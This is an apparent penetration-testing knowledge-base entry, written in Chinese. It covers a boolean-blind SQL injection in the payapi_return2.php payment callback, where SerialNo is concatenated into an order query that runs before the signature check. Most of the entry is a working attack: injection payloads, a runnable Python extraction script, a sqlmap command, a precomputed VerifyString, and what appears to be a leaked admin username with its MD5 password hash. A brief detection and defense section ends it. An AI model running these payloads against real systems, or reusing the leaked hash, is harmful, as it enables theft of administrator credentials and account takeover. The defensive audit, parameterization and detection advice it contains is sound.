---
id: web-generic-sqli-payment-callback-serialno-trim-concat-boolean-blind
title: 支付回调 payapi_return2.php 的 SerialNo 只 trim 未走框架 SQL 过滤就拼进 ordernum 单引号查询：VerifyString 签名校验在查询之后不挡注入，按「订单未找到/订单金额不符」两种回显布尔盲注读出管理员 MD5 口令
type: scenario
domain: web
path: web/generic/sqli
technique: payapi-return2-serialno-concat-verify-after-query-boolean-blind
tags:
- php
- sqli
- blind
- boolean
- mysql
- payment-callback
- order-oracle
- verify-string
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1403
  verified_at: '2026-12-20T02:52:32+08:00'
  notes: 已对照原文及图2/3/4/5 核对：payapi_return2.php 的 AttachString=e138 分支 SerialNo 仅 trim 拼进 ordernum 单引号查询、VerifyString 校验在订单查询之后、SerialNo=0'or(0)#→订单未找到 / 0'or(1)#→订单金额不符（图2/3）、aye.py ascii(substr(concat(username,0x3a,password))) 盲注与 sqlmap --string/--technique B 参数、读 kss_tb_manager id=1 得 axing:8ccf03839a8c63a3a9de17fa5ac6a192，均与原文/截图一致；验证时修正 VerifyString 示例措辞（原文参数为 UserID=1、Money=100、Status=1、MerchantKey=1，md5 已本地核算为 ebd95c4233e8c02fe0854306afd71bee）。未实际复现。
url: /docs/web/generic/sqli/web-generic-sqli-payment-callback-serialno-trim-concat-boolean-blind/
draft: false
kb_aliases:
- SerialNo 注入
- payapi_return2.php
- VerifyString 校验绕过
- 订单金额不符 布尔盲注
- 订单未找到 回显
- 支付回调 SQL 注入
- kss_tb_manager 盲注
- AttachString=e138
- sqlmap --string 布尔盲注
---

## 一句话结论

支付回调接口 `kss_inc/payapi_return2.php` 在 `AttachString=e138` 分支对 `$_POST['SerialNo']` 只做 `trim()`、没调框架的 SQL 过滤，就拼进 `select * from kss_tb_order where ordernum='<SerialNo>'`；请求虽带 `VerifyString` 签名（`md5("SerialNo=…&UserID=…&Money=…&Status=…&AttachString=e138&MerchantKey=…")`），但该比对在订单查询给出回显之后，不挡注入。用 `SerialNo=0'or(0)#` 回显「订单未找到!」、`SerialNo=0'or(1)#` 回显「订单金额不符!」两种不同文案当 0/1 信号做布尔盲注，可逐字符读出 `kss_tb_manager` 里 id=1 的 `concat(username,0x3a,password)`——管理员用户名与其口令 md5。

## 原理

- **入口与分支**：`payapi_return2.php` 在 `AttachString` 为 `e138` 时进入该分支，`SerialNo`、`UserID`、`Status`、`Money`、`VerifyString` 等 POST 参数 trim 后使用，整个过程没有经过框架的 SQL 过滤器。
- **注入点**：订单查询写成 `select * from kss_tb_order where ordernum='".$SerialNo."'`（单引号内直接拼接）。`SerialNo=0` 查不到 → 「订单未找到!」；`SerialNo=0'or(1)#` 让 WHERE 恒真（`#` 注释掉尾部单引号）→ 查到订单但 Money=100 与订单不符 → 「订单金额不符!」。两种回显天然构成 Boolean 盲注的 0/1 信号。
- **VerifyString 不挡注入**：签名串为 `strtolower(md5("SerialNo=".$SerialNo."&UserID=".$e138set."&Money=".$Money."&Status=".$Status."&AttachString=e138&MerchantKey=".$e138key))`；`AttachString=e138` 时 `e138set`/`e138key` 是固定值，正常请求可自算（原文取 UserID=1、Money=100、Status=1、MerchantKey=1 得 `ebd95c4233e8c02fe0854306afd71bee`）。但代码先按 SerialNo/Money 查询订单并输出提示，VerifyString 的比对只是把标志位置 TRUE/FALSE，在查询分支之外，所以带入可预期 VerifyString 让流程走到查询即可，注入不受签名校验约束。
- **盲注语法（MySQL）**：`0'or(ascii(substr((select(concat(username,0x3a,password))from(kss_tb_manager)where(id=1)),<pos>,1))=<guess>)#`；响应含「订单金额不符」即 guess 命中该位；`0x3a` 是冒号，一次把 username 与 password 串起来读。
- **表结构线索**：从源码 `kss_inc/db_function.php` 的登录逻辑看到 `select * from kss_tb_manager where id=1`（username、password 字段，登录时对比 `md5(username.password)`）——所以 password 字段存的就是口令 md5；拿到后不必解明文（同文另一卡直接用它伪造 cookie）。
- **sqlmap 视角**：这是布尔回显型 blind，需要 `--string="订单金额不符"` 做 TRUE 判定、`--technique B`；因为参数多、要带齐 e138 分支字段并保持 VerifyString 可预期，`--risk 3 --level 5`。

## 触发条件

- 接口把请求参数（SerialNo 等）仅 trim 就拼进 SQL（单引号字符串内），无参数化/过滤。
- 至少有两种可区分回显：订单存在但金额不符（TRUE）/订单未找到（FALSE），可以当布尔信号；且查询在 VerifyString 等签名校验之前执行或签名可自算。
- 请求带齐分支要求的参数（AttachString=e138、UserID、Money、Status、MerchantKey、VerifyString）才能进入该分支。
- 目标表同库可读（kss_tb_manager），数据库用户有 SELECT 权限。

## 利用步骤

1. 抓包/读码得到 `kss_inc/payapi_return2.php` e138 分支的参数：SerialNo、UserID、Money、Status、AttachString、MerchantKey、VerifyString。
2. 验证布尔信号：`SerialNo=0'or(0)#` → 「订单未找到!」；`SerialNo=0'or(1)#` → 「订单金额不符!」。
3. 读 `kss_inc/db_function.php` 登录逻辑：`select * from kss_tb_manager where id=1`，username/password 两列，登录对比 `md5(username.password)`。
4. 写脚本逐位盲注 `concat(username,0x3a,password)`（或 sqlmap -r 带 `--string`），charset 覆盖字母数字与符号。
5. 拿到管理员用户名与口令 md5；由于登录校验用 `md5(username.password)`，后续用该 md5 伪造 cookie，而不是拿明文去登录（明文也可能被改过/未知）。

## PoC

```python
# 原文 aye.py 的等价脚本（原文是 python2；此处改写为 python3 requests 风格）
import requests
url = "http://<target>:<port>/kss_inc/payapi_return2.php"
chars = 'abcdefghijklmnopqrstuvwxyz_0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ=+-*/{}?!:@#$%&()[],. '
result = ''
for i in range(1, 1000):
    for j in chars:
        payload = "0'or(ascii(substr((select(concat(username,0x3a,password))from(kss_tb_manager)where(id=1)),%d,1))=%d)#" % (i, ord(j))
        data = {'SerialNo': payload, 'UserID': 1, 'Money': 100, 'Status': 1,
                'AttachString': 'e138', 'MerchantKey': 1,
                'VerifyString': 'ebd95c4233e8c02fe0854306afd71bee'}
        r = requests.post(url, data=data)
        if '订单金额不符' in r.text:
            result += j
            print(result)
            break
```

```text
# sqlmap 用法（原文）
sqlmap -r burp.txt -p SerialNo --dbms mysql --risk 3 --level 5 --string="订单金额不符" --technique B

# burp.txt 中的请求（原文）：POST /kss_inc/payapi_return2.php
SerialNo=0&UserID=1&Money=100&Status=1&AttachString=e138&MerchantKey=1&VerifyString=ebd95c4233e8c02fe0854306afd71bee
```

## 变体与关联

- 变体：布尔信号可以是「订单未找到/订单金额不符」这类不同错误文案；也可换时间盲注（sleep）或改 `--technique` 提取；`#` 被过滤或需 URL 编码时试 `%23`、`-- `、`/*`。
- 关联：[[web-generic-sqli-thinkphp-db-where-string-concat-put-id-username]]（框架 where 字符串拼接注入的一般形态）、[[web-generic-auth-cookie-md5-password-cookkey-ver-forge]]（同文后续：用 SQLi 读到的口令 md5 伪造管理员 cookie，无需明文）。
- 边界：若签名校验被改成「先校验再查询」且签名串含未过滤的 SerialNo 无法自洽，则此路不通；库用户无权限读 kss_tb_manager、表名字段改名需调整 payload；盲注请求需带齐分支参数否则不进查询逻辑。

## 检测与防御

- 审计：grep `$_POST['SerialNo']` 等直接拼进 SQL 的写法（`where ordernum='".$x."'`）；trim 不是过滤；检查签名校验与查询的先后顺序。
- 防御：参数化查询（PDO 预处理）；签名校验必须在任何业务查询之前、失败即返回；不同失败原因统一同一提示文案，不给客户端布尔 oracle。
- 检测：同一 IP 对 payapi_return2.php 的高频 POST；SerialNo 里出现引号/`or`/`#`/`ascii(substr(` 等 SQL 特征；「订单金额不符」响应异常多。
